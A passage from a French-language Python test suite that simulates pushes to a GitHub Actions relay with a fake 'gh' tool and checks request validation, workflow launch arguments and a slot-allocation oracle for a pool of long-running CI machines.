            lancer(["git", "init", "-q", "-b", branche, r])
            open(os.path.join(r, "LISEZMOI.txt"), "w").write("base\n")
            if modifier:
                os.makedirs(os.path.join(r, "demandes"))
                open(os.path.join(r, NOM), "w").write("serie=HL\n")
            lancer(["git", "-C", r, "add", "-A"])
            lancer(["git", "-C", r, "commit", "-q", "-m", "base"])
            avant = "0" * 40 if nouvelle_branche else lancer(["git", "-C", r, "rev-parse", "HEAD"])[1].strip()
            for k in range(autres_commits):
                open(os.path.join(r, f"code_{k}.py"), "w").write("x = 1\n")
                lancer(["git", "-C", r, "add", "-A"])
                lancer(["git", "-C", r, "commit", "-q", "-m", "code"])
            for chemin, octets in fichiers:
                os.makedirs(os.path.dirname(os.path.join(r, chemin)), exist_ok=True)
                open(os.path.join(r, chemin), "wb").write(octets)
            lancer(["git", "-C", r, "add", "-A"])
            lancer(["git", "-C", r, "commit", "-q", "-m", "demande"])
            return avant, lancer(["git", "-C", r, "rev-parse", "HEAD"])[1].strip(), r

        def relayer(branche, fichiers, en_cours='[{"status": "completed"}, {"status": "completed"}]', circuit=True,
                    **forme):
            """Joue le relais sur une poussée imitée ; rend (code, sortie, appels de gh).

            ① RÔLE — Jouer le pas « relayer » du relais fabriqué comme GitHub le jouerait sur cette poussée.
            ② CONTEXTE D'APPEL — `tour`, pour chaque cas V et P.
            ③ ENTRÉE — `branche`, `fichiers`, `en_cours` (ce que le faux gh répond au compte des passages en cours), `forme` (passé à `depot`).
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — TROIS valeurs : code du pas, sa sortie, la liste des appels de gh ({args, repo, jeton}). [rend: 3]
            ⑥ TRAITEMENT — contexte github.* imité ; environnement du bloc « env: » résolu ; bash -e -o pipefail ; le faux gh en tête du PATH.
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Fiche en tête, ⑥.
            ⑨ CE QUI CLOCHE — Le PATH réel suit le faux : une commande absente de la machine manquerait comme sur GitHub, pas davantage.
            ⑩ EFFET — Écrit dans le dossier jetable du tour.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            # le circuit (ajout du 08-11-2026, 18h06) : une demande sans « circuit= » reçoit « circuit=series » en tête,
            # sauf `circuit=False` (cas P32) — les demandes des séries écrites avant l'ajout restent lisibles ici
            if circuit:
                fichiers = [(c, o if c != NOM or b"circuit=" in o else b"circuit=series\n" + o) for c, o in fichiers]
            avant, apres, r = depot(branche, fichiers, **forme)
            rt = os.path.join(d, f"rt_{compteur[0]}")
            os.makedirs(rt)
            journal = os.path.join(rt, "gh.jsonl")
            contexte = {"github.event.before": avant, "github.sha": apres, "github.ref_name": branche,
                        "github.repository": "essai/public", "github.token": "jeton-fictif-du-passage"}
            env = dict(GIT_ENV, PATH=outils + os.pathsep + os.environ["PATH"], RUNNER_TEMP=rt,
                       FAUX_GH_JOURNAL=journal, FAUX_GH_PASSAGES=en_cours, **resoudre(env_relais, contexte))
            c, o = lancer(["bash", "--noprofile", "--norc", "-e", "-o", "pipefail", "-c", script_relais], env=env, cwd=r)
            appels = [json.loads(l) for l in open(journal, encoding="utf-8")] if os.path.exists(journal) else []
            return c, o, appels

        def lances(appels):
            """Rend les appels « gh workflow run » d'une liste d'appels de gh.

            ① RÔLE — Isoler les lancements.
            ② CONTEXTE D'APPEL — `tour`.
            ③ ENTRÉE — `appels` : la liste rendue par `relayer`.
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — UNE valeur : la sous-liste. [rend: 1]
            ⑥ TRAITEMENT — filtre sur les deux premiers arguments.
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Un refus se juge à ZÉRO lancement, une acceptation à UN.
            ⑨ CE QUI CLOCHE — —
            ⑩ EFFET — Aucun.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            return [a for a in appels if a["args"][:2] == ["workflow", "run"]]

        def suivre(nom, branche, demande, appel):
            """Suit un « gh workflow run » jusqu'au joueur ; rend la liste des écarts à l'attendu.

            ① RÔLE — Le cœur de l'épreuve : ce que lit le joueur = ce que dit la demande (et la table pour le reste).
            ② CONTEXTE D'APPEL — `tour`, pour chaque demande valide qui lance.
            ③ ENTRÉE — `nom` du cas ; `branche` ; `demande` : le texte déposé ; `appel` : l'appel « gh workflow run ».
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — UNE valeur : la liste des écarts (vide : conforme). [rend: 1]
            ⑥ TRAITEMENT — arguments de gh lus strictement ; entrées contrôlées contre celles déclarées par le circuit des séries, défauts appliqués ; attendu calculé depuis la demande et la table ; pas « matrice », puis « Jouer la part » par ligne et « Rassembler » par série, chacun joué avec son environnement résolu ; lectures par `lire_les_arguments` du joueur et du rassembleur ; comparaison champ par champ.
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Fiche en tête, ⑧ (le lot 262 arrêté, n°298).
            ⑨ CE QUI CLOCHE — L'horodatage du relevé est jugé par sa forme seulement (il dépend de l'heure). La conversion des types par GitHub est imitée (str).
            ⑩ EFFET — Écrit dans le dossier jetable du tour.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            ecarts = []
            a = appel["args"]
            if a[2:5] != [os.path.basename(F.CIRCUIT_SERIES), "--ref", branche] or (len(a) - 5) % 2:
                return [f"{nom} : gh workflow run mal formé : {a}"]
            if appel["repo"] != "essai/public" or appel["jeton"] != "jeton-fictif-du-passage":
                ecarts.append(f"{nom} : gh lancé sans le dépôt ou le jeton du passage")
            donnees = {}
            for k in range(5, len(a), 2):
                cle, egal, valeur = a[k + 1].partition("=")
                if a[k] != "-f" or not egal or cle in donnees:
                    return ecarts + [f"{nom} : argument de gh refusé (forme, ou entrée donnée deux fois) : {a[k:k + 2]}"]
                donnees[cle] = valeur
            # GitHub : entrées non déclarées refusées, choix hors liste refusés, nombres lus, défauts appliqués
            for cle, valeur in donnees.items():
                e = entrees.get(cle)
                if e is None:
                    return ecarts + [f"{nom} : entrée non déclarée par le circuit des séries : {cle}"]
                if e["options"] is not None and valeur not in e["options"]:
                    return ecarts + [f"{nom} : choix refusé par GitHub : {cle}={valeur}"]
                if e["type"] == "number" and not re.fullmatch(r"[0-9]+", valeur):
                    return ecarts + [f"{nom} : nombre illisible : {cle}={valeur}"]
            boutons = {cle: donnees.get(cle, e["default"]) for cle, e in entrees.items()}
            # l'attendu, depuis la demande (lue ici) et la table
            lu = dict(l.split("=", 1) for l in demande.split("\n") if l and not l.startswith("#"))
            if boutons.get("version") != branche:
                ecarts.append(f"{nom} : version {boutons.get('version')}, attendue {branche}")
            # A-811 (15-11-2026) : la pointe de la demande arrive telle quelle à l'entrée « pointe » du bouton
            if boutons.get("pointe", "") != lu.get("pointe", ""):
                ecarts.append(f"{nom} : pointe {boutons.get('pointe')!r}, attendue {lu.get('pointe', '')!r}")
            choisies = sorted(ref) if lu["serie"] == "toutes" else [lu["serie"]]
            attendu = {s: (ref[s][0], int(lu.get(f"parts_{s.lower()}", ref[s][1])),
                           int(lu.get(f"lot_{s.lower()}", ref[s][2])), ref[s][3]) for s in choisies}
            # le pas matrice, avec les entrées du bouton
            rt = tempfile.mkdtemp(prefix="rt_matrice_", dir=d)
            sortie = os.path.join(rt, "sortie")
            contexte = {f"inputs.{k}": v for k, v in boutons.items()}
            env = dict(GIT_ENV, PATH=outils + os.pathsep + os.environ["PATH"], GITHUB_OUTPUT=sortie, RUNNER_TEMP=rt,
                       **resoudre(env_matrice, contexte))
            c, o = lancer(["bash", "--noprofile", "--norc", "-e", "-o", "pipefail", "-c", script_matrice], env=env,
                          cwd=version)
            if c != 0:
                return ecarts + [f"{nom} : pas matrice code {c} : {o[-300:]}"]
            sorties = dict(l.split("=", 1) for l in open(sortie, encoding="utf-8").read().split("\n") if "=" in l)
            matrice, series = json.loads(sorties["matrice"]), json.loads(sorties["series"])
            # étape FILE-2 : la k-ième entrée de chaque matrice prend la place ((p − 1 + k) modulo PLACES_LONGUES) + 1, p
            # la première place transmise par le relais (1 si elle n'est pas une place du réservoir)
            pp = boutons.get("premiere_place") or ""
            p0 = int(pp) if re.fullmatch(r"[0-9]{1,2}", pp) and 1 <= int(pp) <= F.PLACES_LONGUES else 1
            for quoi, liste in (("matrice", matrice), ("series", series)):
                vues = [x.get("place") for x in liste]
                voulues = [str((p0 - 1 + k) % F.PLACES_LONGUES + 1) for k in range(len(liste))]
                if vues != voulues:
                    ecarts.append(f"{nom} : places de la {quoi} {vues} au lieu de {voulues}")
            # chaque ligne de matrice → « Jouer la part » → lecture du joueur
            par_serie = {}
            for ligne in matrice:
                rt = tempfile.mkdtemp(prefix="rt_part_", dir=d)
                journal = os.path.join(rt, "unshare.jsonl")
                contexte = {f"matrix.{k}": v for k, v in ligne.items()}
                contexte["runner.temp"] = rt
                env = dict(GIT_ENV, PATH=outils + os.pathsep + os.environ["PATH"], RUNNER_TEMP=rt,
                           FAUX_UNSHARE_JOURNAL=journal, FAUX_UNSHARE_CODE="0", **resoudre(env_jouer, contexte))
                lancer(["bash", "--noprofile", "--norc", "-e", "-o", "pipefail", "-c", script_jouer], env=env, cwd=rt)
                commandes = [json.loads(l) for l in open(journal, encoding="utf-8")] if os.path.exists(journal) else []
                if len(commandes) != 1 or commandes[0][:5] != ["-rn", "python3", "-B", "-u", JOUEUR]:
                    return ecarts + [f"{nom} : « Jouer la part » n'a pas lancé le joueur une fois : {commandes}"]
                try:
                    lus = J.lire_les_arguments(commandes[0][5:])
                except ValueError as e:
                    return ecarts + [f"{nom} : le joueur refuse sa ligne de commande : {e}"]
                if lus["racine"] != os.path.realpath(os.path.join(rt, "depot")) or \
                        lus["travail"] != os.path.realpath(os.path.join(rt, "travail")):
                    ecarts.append(f"{nom} : racine ou travail du joueur : {lus['racine']}, {lus['travail']}")
                serie = ligne.get("serie")
                par_serie.setdefault(serie, []).append(lus)
            if sorted(par_serie) != sorted(attendu):
                ecarts.append(f"{nom} : séries jouées {sorted(par_serie)}, attendues {sorted(attendu)}")
            for s, lus_s in par_serie.items():
                if s not in attendu:
                    continue
                epreuve, n, lot, modele = attendu[s]
                motif = re.escape(modele).replace(r"\*", HORODATAGE)
                if sorted(x["part"] for x in lus_s) != list(range(n)):
                    ecarts.append(f"{nom} : série {s} : parts lues {sorted(x['part'] for x in lus_s)}, attendues 0..{n - 1}")
                for x in lus_s:
                    vu = (x["epreuve"], x["nb_parts"], x["lot"])
                    if vu != (epreuve, n, lot) or not re.fullmatch(motif, x["releve"]):
                        ecarts.append(f"{nom} : série {s} : le joueur lit {vu}, {x['releve']} ; attendu "
                                      f"{(epreuve, n, lot)}, {modele}")
                        break
                if len({x["releve"] for x in lus_s}) != 1:
                    ecarts.append(f"{nom} : série {s} : plusieurs relevés pour une série")
            # chaque série → « Rassembler » → lecture du rassembleur
            for ligne in series:
                rt = tempfile.mkdtemp(prefix="rt_rass_", dir=d)
                journal = os.path.join(rt, "unshare.jsonl")
                contexte = {f"matrix.{k}": v for k, v in ligne.items()}
                contexte.update({"runner.temp": rt, "needs.preparer.outputs.sha": "f" * 40})
                env = dict(GIT_ENV, PATH=outils + os.pathsep + os.environ["PATH"], RUNNER_TEMP=rt,
                           FAUX_UNSHARE_JOURNAL=journal, FAUX_UNSHARE_CODE="2", GITHUB_RUN_ID="1",
                           **resoudre(env_rass, contexte))
                lancer(["bash", "--noprofile", "--norc", "-e", "-o", "pipefail", "-c", script_rass], env=env, cwd=rt)
                commandes = [json.loads(l) for l in open(journal, encoding="utf-8")] if os.path.exists(journal) else []
                if len(commandes) != 1 or commandes[0][:5] != ["-rn", "python3", "-B", "-u", RASSEMBLEUR]:
                    ecarts.append(f"{nom} : « Rassembler » n'a pas lancé le rassembleur une fois : {commandes}")
                    continue
                try:
                    lus = R.lire_les_arguments(commandes[0][5:])
                except ValueError as e:
                    ecarts.append(f"{nom} : le rassembleur refuse sa ligne de commande : {e}")
                    continue
                if lus["depuis"] != os.path.realpath(os.path.join(rt, "parts")) or \
                        lus["travail"] != os.path.realpath(os.path.join(rt, "rassemble")):
                    ecarts.append(f"{nom} : série {ligne.get('serie')} : le rassembleur lit depuis={lus['depuis']}, "
                                  f"travail={lus['travail']}")
                parts_s = par_serie.get(ligne.get("serie")) or [{}]
                if (lus["epreuve"], lus["releve"]) != (parts_s[0].get("epreuve"), parts_s[0].get("releve")):
                    ecarts.append(f"{nom} : série {ligne.get('serie')} : le rassembleur lit {lus['epreuve']}, "
                                  f"{lus['releve']} ; les parts {parts_s[0].get('epreuve')}, {parts_s[0].get('releve')}")
            return ecarts

        # V : les demandes valides
        for nom, branche, demande in VALIDES:
            c, o, appels = relayer(branche, [(NOM, demande.encode())])
            a_blanc = "a_blanc=oui" in demande
            if c != 0 or len(lances(appels)) != (0 if a_blanc else 1):
                faux.append(f"{nom} : relais code {c}, {len(lances(appels))} lancement(s) : {o[-300:]}")
                continue
            listes = [x["args"] for x in appels if x["args"][:2] == ["run", "list"]]
            # 15-11-2026 (GHUB ②) : les passages des circuits longs, séries d'abord ; étape FILE-2 (20-11-2026) : la
            # certification aussi, ses tranches occupent des places
            if [x[2:4] for x in listes] != [["--workflow", w] for w in LONGS]:
                faux.append(f"{nom} : le relais n'a pas regardé les passages du groupe des machines longues : {listes}")
            if a_blanc:
                if "A BLANC" not in o or "parts_hl 5 ; lot_hl 9" not in o:
                    faux.append(f"{nom} : le journal à blanc ne dit pas les valeurs : {o[-300:]}")
                continue
            if lances(appels)[0]["args"][-4:-2] != ["-f", "premiere_place=1"]:
                faux.append(f"{nom} : aucun passage en cours, la première place lancée n'est pas la 1 : "
                            f"{lances(appels)[0]['args'][-4:]}")
            faux += suivre(nom, branche, demande, lances(appels)[0])
        # V0 (tour 2, I-1) : le bouton « Run workflow » appuyé SANS relais, aucune entrée donnée sauf la version : les
        # valeurs par défaut DÉCLARÉES par le circuit des séries doivent mener le joueur aux valeurs de la table (et T0
        # confronte la table au témoin). Le relais passe toujours toutes les valeurs : sans ce cas, les défauts du bouton
        # n'étaient jamais exercés.
        faux += suivre("V0 bouton sans relais", "main", "serie=" + str(entrees.get("serie", {}).get("default")),
                       {"args": ["workflow", "run", os.path.basename(F.CIRCUIT_SERIES), "--ref", "main", "-f",
                                 "version=main"], "repo": "essai/public", "jeton": "jeton-fictif-du-passage"})
        # P : les demandes piégées, chacune refusée pour sa raison, rien de lancé
        M = F.PLACES_LONGUES

        def attendu_premiere(titres, w):
            """Rend la première place que le relais doit choisir : l'ORACLE de l'épreuve, écrit ici sans le relais.

            ① RÔLE — Recalculer, en Python, le choix des places décrit dans l'en-tête du relais (étape FILE-2).
            ② CONTEXTE D'APPEL — `tour`, cas P27, P29, Q, E5, X9, X10.
            ③ ENTRÉE — `titres` : les titres des passages non finis ; `w` : le nombre de jobs de la demande.
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — UNE valeur : la première place (texte). [rend: 1]
            ⑥ TRAITEMENT — charge de chaque place : « … places p+n » charge n places à partir de p (en tournant, n NON
              borné depuis le 10-12-2026 : au-delà de PLACES_LONGUES, une place porte deux jobs ou plus) ; un autre
              titre est ignoré ; la fenêtre de w places consécutives (au moins 1, en tournant, w non borné) de plus
              petite charge ; à charge égale, celle dont la PREMIÈRE place est la moins chargée
              (CHOISIR_LES_PLACES du fabricant, pièce du RÉPARTITEUR DE TRAVAUX nommé par Jean-Luc le 09-12-2026) ;
              à égalité encore, la première.
            ⑦ UNITÉ — Un numéro de place.
            ⑧ POURQUOI — Une seconde écriture, indépendante, du même choix : l'épreuve compare deux calculs.
            ⑨ CE QUI CLOCHE — —
            ⑩ EFFET — Aucun.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            charge = [0] * (M + 1)
            for titre in titres:
                m = re.search(r" places ([1-9][0-9]?)\+([1-9][0-9]{0,2})$", titre or "")
                if m and 1 <= int(m.group(1)) <= M and int(m.group(2)) >= 1:
                    for i in range(int(m.group(2))):
                        charge[(int(m.group(1)) - 1 + i) % M + 1] += 1
            w = max(1, w)
            sommes = [sum(charge[(q - 1 + i) % M + 1] for i in range(w)) for q in range(1, M + 1)]
            couples = [(sommes[q - 1], charge[q]) for q in range(1, M + 1)]
            return str(couples.index(min(couples)) + 1)

        def accepte(nom, premiere, nombre, c, o, appels):
            """Range parmi les cas faux une demande qui n'est pas lancée, une fois, sur les places attendues.

            ① RÔLE — Juger un cas du réservoir (étape FILE-2, 20-11-2026).
            ② CONTEXTE D'APPEL — `tour`, pour les cas P27, P29, Q, E5, X9, X10.
            ③ ENTRÉE — `nom` ; `premiere`, `nombre` : la première place et le nombre de places attendus (textes) ; `c`, `o`,
              `appels` : ce que rend `relayer`.
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — Aucune valeur : ajoute à `faux`. [rend: rien]
            ⑥ TRAITEMENT — faux si code non nul, ou pas exactement un lancement, ou s'il ne finit pas par
              « -f premiere_place=<premiere> -f nombre_de_places=<nombre> ».
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Une demande n'est JAMAIS refusée pour un passage en cours (A-884 ②, décision du 20-11-2026 à
              20h52) : elle part, sur les places les moins chargées.
            ⑨ CE QUI CLOCHE — La file elle-même est celle de GitHub (« queue: max ») : elle n'est pas imitée ici.
            ⑩ EFFET — Ajoute à la liste `faux` du tour.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            l = lances(appels)
            if c != 0 or len(l) != 1 or l[0]["args"][-4:] != ["-f", f"premiere_place={premiere}", "-f",
                                                               f"nombre_de_places={nombre}"]:
                faux.append(f"{nom} : code {c}, lancements {[x['args'][-4:] for x in l]}, places attendues "
                            f"{premiere}+{nombre} : {o[-200:]}")

        def refus(nom, attendu, c, o, appels):
            """Range parmi les cas faux une demande piégée qui n'est pas refusée pour sa raison.

            ① RÔLE — Juger un cas P.
            ② CONTEXTE D'APPEL — `tour`, pour chaque cas P.
            ③ ENTRÉE — `nom` ; `attendu` : un fragment du message de refus ; `c`, `o`, `appels` : ce que rend `relayer`.
            ④ CONDITIONS D'ENTRÉE — —
            ⑤ SORTIE — Aucune valeur : ajoute à `faux`. [rend: rien]
            ⑥ TRAITEMENT — faux si code nul, ou un lancement, ou pas de « DEMANDE REFUSEE », ou pas le fragment.
            ⑦ UNITÉ — —
            ⑧ POURQUOI — Un refus pour une AUTRE raison masquerait une garde retirée (mesuré par S15 : sans le contrôle ASCII, l'accent est encore refusé, par le motif de la ligne).
            ⑨ CE QUI CLOCHE — —
            ⑩ EFFET — Ajoute à la liste `faux` du tour.
            ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            if c == 0 or lances(appels) or "DEMANDE REFUSEE" not in o or attendu not in o:
                faux.append(f"{nom} : code {c}, {len(lances(appels))} lancement(s), message : {o.strip()[-200:]!r}")

        for nom, demande, attendu in PIEGEES:
            refus(nom, attendu, *relayer("main", [(NOM, demande.encode("utf-8"))]))
        refus("P21 deux fichiers dans le commit", "UN seul fichier",
              *relayer("main", [(NOM, b"serie=HL\n"), ("programmes/X.py", b"x = 1\n")]))
        refus("P22 deux commits dans la poussée", "plus d'un commit",
              *relayer("main", [(NOM, b"serie=HL\n")], autres_commits=1))
        refus("P23 nom hors de demandes/SERIE_<date>.txt", "nom refuse",
              *relayer("main", [("demandes/serie.txt", b"serie=HL\n")]))
        refus("P24 fichier modifié, non ajouté", "pas ajoute", *relayer("main", [(NOM, b"serie=Yahoo\n")], modifier=True))
        refus("P25 branche créée par la poussée", "pointe d'avant",
              *relayer("main", [(NOM, b"serie=HL\n")], nouvelle_branche=True))
        refus("P26 branche qui n'est pas une version", "branche", *relayer("autre", [(NOM, b"serie=HL\n")]))
        refus("P30 version en attente sans pointe (A-811)", "pointe manque",
              *relayer("travail-essai", [(NOM, b"serie=HL\n")]))
        # P27, P29 (étape FILE-2, 20-11-2026) : un passage en cours ou en attente n'est JAMAIS un refus ; la demande part
        # sur les places libres. Chaque état non fini doit être vu. La demande règle 2 machines (parts_hl=2) : avec les
        # machines de la table, une fenêtre pourrait couvrir tout le réservoir, et le choix ne se verrait plus.
        hl = "2"
        DHL = b"serie=HL\nparts_hl=2\n"
        for etat in ("in_progress", "queued", "waiting", "pending", "requested"):   # N1 de Cowork (tour 2)
            accepte(f"P27 un passage des séries « {etat} » d'une autre branche, places 1+{hl}",
                    attendu_premiere(["x places 1+" + hl], int(hl)), hl,
                    *relayer("main", [(NOM, DHL)], en_cours=json.dumps(
                        [{"status": "completed", "displayTitle": "Series longues de sabotages places 7+3"},
                         {"status": etat, "displayTitle": "Series longues de sabotages places 1+" + hl}])))
        # (tour 3, C7 de Cowork) un passage ancien en attente derrière 30 passages récents finis : il doit être vu
        accepte("P29 un passage en attente derrière 30 passages finis", attendu_premiere(["x places 4+2"], int(hl)), hl,
                *relayer("main", [(NOM, DHL)], en_cours=json.dumps(
                    [{"status": "completed", "displayTitle": "y places 1+18"}] * 30
                    + [{"status": "queued", "displayTitle": "Series longues de sabotages places 4+2"}])))
        # Q : LE RÉSERVOIR (étape FILE-2) — plusieurs demandes en même temps, chacune sur la fenêtre de places la moins
        # chargée ; jamais un refus. Chaque cas : les titres en cours, la place attendue (oracle), et une valeur écrite
        # à la main qui doit être celle de l'oracle (pour que l'oracle lui-même soit éprouvé).
        def passage(titre, etat="in_progress"):
            """Rend un passage imité, tel que « gh run list --json status,displayTitle » le décrit.

            ① RÔLE — Écrire un passage non fini d'un circuit long. ② CONTEXTE D'APPEL — `tour`, cas Q.
            ③ ENTRÉE — `titre` ; `etat`. ④ CONDITIONS D'ENTRÉE — — ⑤ SORTIE — UNE valeur : le dictionnaire. [rend: 1]
            ⑥ TRAITEMENT — — ⑦ UNITÉ — — ⑧ POURQUOI — Le relais lit les places d'un passage dans son titre.
            ⑨ CE QUI CLOCHE — — ⑩ EFFET — Aucun. ⑪ TERMINAISON — Rend la main. [sort: non]
            """
            return {"status": etat, "displayTitle": titre}
        w_hl = int(hl)
        for nom, titres, a_la_main in (
                ("Q1 une autre demande en cours sur les places 1+3 : la 2e part après", ["Series longues de sabotages places 1+3"],
                 "4" if w_hl <= M - 3 else None),
                ("Q2 un titre sans places est ignoré : place 1", ["Series longues de sabotages"], "1"),
                ("Q3 deux demandes, 3+4 et un réservoir plein (1+18) : les places 1-2, avant les places prises",
                 ["a places 3+4", "b places 1+18"], "1" if w_hl <= 2 else None),
                ("Q4 une fenêtre qui tourne après la place 18 (16+5)", ["a places 16+5"], "3" if w_hl <= M - 5 else None),
                ("Q5 la certification de nuit (places 1+15)", ["Certifier la version places 1+15"], "16"),
                # D-2 de Cowork (20-11-2026) : « 08 » se lirait en octal et arrêterait le compte de TOUS les titres :
                # un titre à zéro de tête est ignoré, le suivant compte
                ("Q9 un titre « places 08+3 » ignoré, le suivant (1+2) compté", ["a places 08+3", "b places 1+2"],
                 "3" if w_hl <= 2 else None),
                ("Q6 des épreuves en attente (places 1+2) et une série en cours (3+2)",
                 ["Epreuves longues d'un tenant places 1+2", "Series longues de sabotages places 3+2"],
                 "5" if w_hl <= M - 4 else None)):
            attendue = attendu_premiere(titres, w_hl)
            if a_la_main is not None and attendue != a_la_main:
                faux.append(f"{nom} : l'oracle rend {attendue}, la valeur écrite à la main {a_la_main}")
            accepte(nom, attendue, hl, *relayer("main", [(NOM, DHL)], en_cours=json.dumps(
                {os.path.basename(F.CIRCUIT_SERIES): [passage(x) for x in titres]})))
        # Q10 (09-12-2026, CHOISIR_LES_PLACES) : SITUATION RECONSTITUÉE de la mesure du 09-12-2026 à 16h05 — 6 places
        # occupées (1 à 6), 12 libres, un passage de 47 jobs pour 18 places : toutes les fenêtres ont la même somme ;
        # l'ancien choix rendait la place 1 (occupée), où le job « preparer » a attendu environ 30 minutes. Attendu : la
        # première place LIBRE, 7 (valeur écrite à la main, confrontée à l'oracle).
        attendue = attendu_premiere(["Epreuves longues d'un tenant places 1+6"], 47)
        if attendue != "7":
            faux.append(f"Q10 : l'oracle rend {attendue}, la valeur écrite à la main 7")
        accepte("Q10 47 jobs pour 18 places, places 1 à 6 prises : la première place choisie est libre (7)", "7", "47",
                *relayer("main", [(NOM, b"serie=HL\nparts_hl=47\n")], en_cours=json.dumps(
                    {os.path.basename(F.CIRCUIT_SERIES): [passage("Epreuves longues d'un tenant places 1+6")]})))
        # Q11 (10-12-2026, A-888, SITUATION RÉELLE de 19h09) : le passage 48607466569 « places 1+25 » met deux jobs sur
        # les places 1 à 7 ; la demande suivante, 24 jobs (48607574154), a pris la place 1 (titre borné à 18 : charge 1
        # partout, fenêtres bornées à 18 toutes égales) et doublé encore les places 1 à 6. Attendu : la place 8
        # (valeur écrite à la main, confrontée à l'oracle) — ses six jobs de trop tombent sur les places 8 à 13, à un
        # job chacune. Mord si le titre est de nouveau borné à 18 (S81).
        # Q12 (10-12-2026) : la fenêtre plus longue que le réservoir — une seule place chargée (la 2, titre « 2+1 »),
        # 20 jobs : la place 1 (libre) mettrait ses deux jobs de trop sur les places 1 et 2 ; la place 3 les met sur 3
        # et 4, libres. Attendu : 3. Mord si la fenêtre est de nouveau bornée à 18 (S82 : toutes les sommes égales,
        # la première place libre, 1, gagne).
        for nom_q, titre_q, w_q, main_q in (
                ("Q11 25 jobs en cours (1+25), 24 de plus : place 8", "Epreuves longues d'un tenant places 1+25", 24, "8"),
                ("Q12 20 jobs, place 2 chargée : place 3", "Epreuves longues d'un tenant places 2+1", 20, "3"),
                # Q13 (10-12-2026) : le second critère (première place libre, S80) n'était éprouvé que par Q10 ; sans
                # borne, les 47 jobs de Q10 ne donnent plus des sommes égales (47 = 2 × 18 + 11), et Q10 se décide par
                # la somme. 36 jobs (deux tours exacts) sur un réservoir où 1+6 est pris : toutes les fenêtres valent
                # 12 ; la première place libre, 7, doit gagner (S80 rend 1).
                ("Q13 36 jobs, places 1 à 6 prises, sommes égales : place 7", "Epreuves longues d'un tenant places 1+6",
                 36, "7")):
            attendue = attendu_premiere([titre_q], w_q)
            if attendue != main_q:
                faux.append(f"{nom_q} : l'oracle rend {attendue}, la valeur écrite à la main {main_q}")
            accepte(nom_q, main_q, str(w_q),
                    *relayer("main", [(NOM, f"serie=HL\nparts_hl={w_q}\n".encode())], en_cours=json.dumps(
                        {os.path.basename(F.CIRCUIT_EPREUVES): [passage(titre_q)]})))
        # Q8 : les titres sont lus dans les TROIS circuits (une demande d'épreuves voit la série en cours)
        if len(table.get("epreuves_longues") or {}) >= 1:
            # UNE ÉPREUVE D'UN TENANT, PAS UNE FAMILLE (A-1620, 22-12-2026) : « MotifDecale », famille en tranches posée en tête de la
            # table le 13-12-2026, n'est pas un code que le relais connaît (ses codes sont MotifDecaleT0…) ; le premier code de la table
            # faisait rougir ce cas depuis ce jour-là. On prend la première épreuve qui ne porte pas « tranches ».
            code0 = [c for c, e in table["epreuves_longues"].items() if "tranches" not in e][0]
            accepte("Q8 épreuves pendant une série (1+10) et une certification (11+3)",
                    attendu_premiere(["s places 1+10", "c places 11+3"], 1), "1",
                    *relayer("main", [(NOM, f"circuit=epreuve\nepreuves={code0}\n".encode())], en_cours=json.dumps(
                        {os.path.basename(F.CIRCUIT_SERIES): [passage("s places 1+10")],
                         os.path.basename(F.CIRCUIT_CERTIFICATION): [passage("c places 11+3", "queued")]})))
        # Q5bis : le titre de la certification porte ses places, même lancée à l'heure (sans entrée) : ses tranches
        # occupent toujours les places 1 … TRANCHES_DE_LA_NUIT
        if not re.search(r'\nrun-name: "Certifier la version[^\n]* places 1\+%d"\n' % F.TRANCHES_DE_LA_NUIT, F.CERTIFICATION or ""):
            faux.append("Q5bis le titre de la certification ne dit pas ses places")
        # Q7 : la propriété du réservoir dans le fabricant — chaque fiche longue est une fiche du réservoir
        for g in (F.SERIES, F.EPREUVES, F.CERTIFICATION):
            if F.largeur_d_une_fiche(g or "")[0] != F.RESERVOIR_DES_PLACES:
                faux.append("Q7 une fiche longue n'est pas une fiche du réservoir des places")
        # (tour 3, C3 de Cowork) une demande d'exactement 1 000 octets passe
        mille = b"circuit=series\nserie=HL\n"
        mille += b"#" * (1000 - len(mille) - 1) + b"\n"
        c, o, appels = relayer("main", [(NOM, mille)])
        if len(mille) != 1000 or c != 0 or len(lances(appels)) != 1:
            faux.append(f"V6 demande de 1000 octets : longueur {len(mille)}, code {c}, {len(lances(appels))} lancement(s) : {o[-150:]}")
        # G (tour 3, N5, N6, N7 de Cowork) : les réglages du GABARIT du relais, que l'empreinte ne garde pas (elle dit
        # seulement « publié = fabriqué ») : déclencheur unique sur demandes/, machine de GitHub, clonage à deux commits
        # sans jeton gardé, et gh employé seulement pour « run list » et « workflow run »
        for nom, motif in (("G1 déclencheur push sur demandes/ seulement", r'\non:\n  push:\n    paths:\n      - "demandes/\*\*"\nconcurrency:'),
                           ("G2 machine de GitHub", r"\n    runs-on: ubuntu-latest\n"),
                           ("G3 clonage à deux commits, sans jeton gardé", r"\n          fetch-depth: 2\n          persist-credentials: false\n")):
            if len(re.findall(motif, F.RELAIS)) != 1:
                faux.append(f"{nom} : le gabarit du relais ne porte plus ce réglage")
        if len(re.findall(r"\nconcurrency:\n  group: demande-de-serie\n  cancel-in-progress: false\n  queue: max\n", F.RELAIS)) != 1:
            faux.append("G5 le relais ne fait pas file de ses propres passages (« queue: max ») : une demande serait annulée")
        usages = sorted(set(re.findall(r"\bgh ([a-z]+ [a-z]+)", F.RELAIS)))
        if usages != ["run list", "workflow run"] or len(re.findall(r"runs-on:", F.RELAIS)) != 1:
            faux.append(f"G4 gh employé autrement que « run list » et « workflow run », ou plus d'un job : {usages}")
        # E : l'examen de certification à la demande (décision de Jean-Luc du 08-11-2026 à 18h06, « Ok vas y ») — une
        # ligne de plus dans CIRCUITS_DU_RELAIS ; la valeur « circuit=examen » doit arriver au bouton de l'examen, et à
        # lui seul, depuis main seulement, sans réglage
